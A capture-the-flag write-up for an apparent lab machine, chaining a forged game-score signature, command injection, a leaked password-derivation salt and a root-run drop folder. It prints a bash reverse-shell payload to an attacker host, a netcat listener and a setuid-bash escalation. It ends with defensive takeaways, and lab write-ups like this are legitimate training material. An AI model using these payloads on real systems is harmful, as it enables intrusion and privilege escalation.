# CyberCreek AoC — Writeup

**Room theme:** Cypher Creek Ransom Portal — a whack-a-mole style minigame guarding a "prize vault," chained into a full box compromise (web → foothold → lateral movement → root).

---

## Flags

| # | Task | Flag |
|---|------|------|
| 1 | Claim the prize the game always promised | `THM{redacted}` |
| 2 | Your first foothold on the machine | `THM{redacted}` |
| 3 | The relay left notes to itself | `THM{redacted}` |
| 4 | The same recipe, every time | `THM{redacted}` |
| 5 | Who really runs the relay | `THM{redacted}` |

---

## 1. Recon

The target served a Flask app on a non-standard port:

```bash
nmap -sV -p- <target-ip>
```

Found HTTP on **31337**, confirmed via headers:

```
Server: Werkzeug/3.1.9 Python/3.12.3
```

The root page (`/`) was a "whack-a-mole" style browser game — click the Bandit Yeti before he vanishes, score increases, and on game-over the score is POSTed to the server for validation.

An initial attempt to go straight for `/console` (assuming an exposed Werkzeug debugger) returned a plain 404 — the debugger wasn't mounted at a static path, so that avenue was abandoned in favor of the actual game logic.

---

## 2. Flag 1 — Forging the win condition

Pulling the client-side JS revealed everything needed to forge a win:

```js
const SCORE_SECRET = "yeti-loves-round-numbers";

async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  const res = await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
  ...
}
```

The score is "protected" by an HMAC-SHA256 signature — but the **secret key used to generate that signature is shipped in the client-side JavaScript**. Anyone can compute a valid signature for any score value, with no need to actually play the game.

### Exploit

```python
import hmac, hashlib, requests

secret = "yeti-loves-round-numbers"
score = 1000  # well above WIN_SCORE

sig = hmac.new(secret.encode(), str(score).encode(), hashlib.sha256).hexdigest()

s = requests.Session()
s.get("http://<target-ip>:31337/")          # establish session cookie
r = s.post("http://<target-ip>:31337/api/score",
            json={"score": score, "sig": sig})
print(r.status_code, r.text)
# 200 {"message":"That's... not supposed to happen.","ok":true,"won":true}

v = s.get("http://<target-ip>:31337/vault")
print(v.text)
```

The server stores the win in the Flask session cookie (`{"won": true}`, base64-visible in the cookie's first segment), and `/vault` checks `session.get("won")` before rendering.

**Flag 1:** `THM{redacted}`

> **Lesson:** a signature only proves possession of the key — if the key is shipped to the client, the client can sign anything.

---

## 3. Flag 2 — Command injection → foothold

The vault page exposed a "file recovery" feature — enter a household name, the server pulls `<household>.enc` back from a "stream" and restores it.

Source (`app.py`) confirmed the vulnerability directly in a comment:

```python
@app.route("/api/recover", methods=["POST"])
def api_recover():
    if not session.get("won"):
        return jsonify({"error": "not authorized"}), 403
    household = request.form.get("household", "")
    # Deliberately vulnerable: the household name is concatenated straight
    # into the shell command that drives the recovery helper.
    cmd = "/opt/cypher-stream/recover.sh " + household
    out = subprocess.check_output(cmd, shell=True, ...)
```

User input is concatenated directly into a shell command with `shell=True` — classic OS command injection.

### Exploit

Using the same authenticated session (post-vault-unlock), submit a household value with a command separator, e.g.:

```
household=creekside_inn; bash -c 'bash -i >& /dev/tcp/<attacker-ip>/4444 0>&1'
```

With a listener running (`nc -lvnp 4444`), this returned a reverse shell as the **`relay`** user.

**Flag 2:** `THM{redacted}` (`/home/relay/user.txt`)

---

## 4. Flag 3 — Secrets hiding in source comments

Enumerating `~/relay-app` and `/opt/cypher-stream` as `relay` turned up `keygen.py`:

```python
"""
Internal tool. Regenerates the operator maintenance account's password
whenever the relay is re-imaged... Derives from the box's own hostname
plus our fixed rotation salt. Deterministic, no state to lose, no secret
to leak in a config file.

Do not commit the salt anywhere public. (B.)
"""
ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]
```

The "secret" rotation salt — meant to keep the derived password unpredictable — was sitting in plaintext in the script's own source, directly contradicting the comment above it.

Running the script on-box reproduced the current operator password:

```bash
python3 keygen.py
# 88986b5ea2e6d9c5
```

**Flag 3:** `THM{redacted}`

---

## 5. Flag 4 — The deterministic design itself

A separate task simply asked to name the root design flaw in plain language: the password "recipe" (hostname + static salt, SHA-256, truncate) **never changes** — same inputs, same output, every single time, which is precisely why it was crackable once the source was readable.

**Flag 4:** `THM{redacted}`

---

## 6. Flag 5 — Root via an unvalidated maintenance drop folder

With the derived password, pivoted from `relay` to `operator`:

```bash
su operator
# password: 88986b5ea2e6d9c5
```

`operator` had no sudo rights (`sudo -l` → *"may not run sudo"*), and no access to `/opt/cypher-stream` (owned by `relay`). But `operator`'s home directory held a telling `README`:

```
Operator,

You don't get sudo. You know why. Whatever needs doing that requires
root, a restart, a cleanup, a config reload, drop it in maintenance/
and it gets picked up and actioned within a few seconds.

Don't make me regret this.

(Y.)
```

A systemd service confirmed the mechanism:

```ini
[Service]
Type=simple
User=root
ExecStart=/usr/bin/python3 /opt/cypher-stream/relay-maintenance-runner.py
Restart=always
```

This root-owned, always-running process watches `~/maintenance/` and executes whatever is dropped there — with **no validation of content, origin, or intent**.

### Exploit

```bash
echo 'chmod u+s /bin/bash' > ~/maintenance/fix.sh
sleep 5
ls -la /bin/bash   # confirm setuid bit set
bash -p            # drop into a root-privileged shell
id                 # euid=0(root)
cat /root/root.txt
```

**Flag 5:** `THM{redacted}`

---

## Full Attack Chain Summary

```
Client-side secret in game.js (SCORE_SECRET)
        │  forge HMAC signature for any score
        ▼
Win the game → session cookie { "won": true } → /vault unlocked
        │
        ▼
Command injection in /api/recover (household param → shell=True)
        │  reverse shell as "relay"
        ▼
Deterministic password derivation leaked in keygen.py comments
        │  hostname + hardcoded salt → operator's password
        ▼
su operator (no sudo, no cypher-stream access)
        │
        ▼
Unvalidated root-run "maintenance" drop folder (systemd service)
        │  drop chmod u+s /bin/bash → picked up & executed as root
        ▼
bash -p → root
```

## Key Takeaways

- **Never trust client-side validation or embedded secrets** — anything shipped to the browser is fully attacker-controlled.
- **Never build shell commands via string concatenation** — use parameterized subprocess calls (`subprocess.run([...], shell=False)`) or strict allow-list validation.
- **"Deterministic" is not the same as "secret"** — a password derived from public/guessable inputs (hostname) plus a committed salt offers no real protection once the derivation logic is exposed.
- **Any process that executes files from a user-writable directory as root is a privilege escalation vector**, regardless of how well-intentioned the workflow ("ops convenience") was.
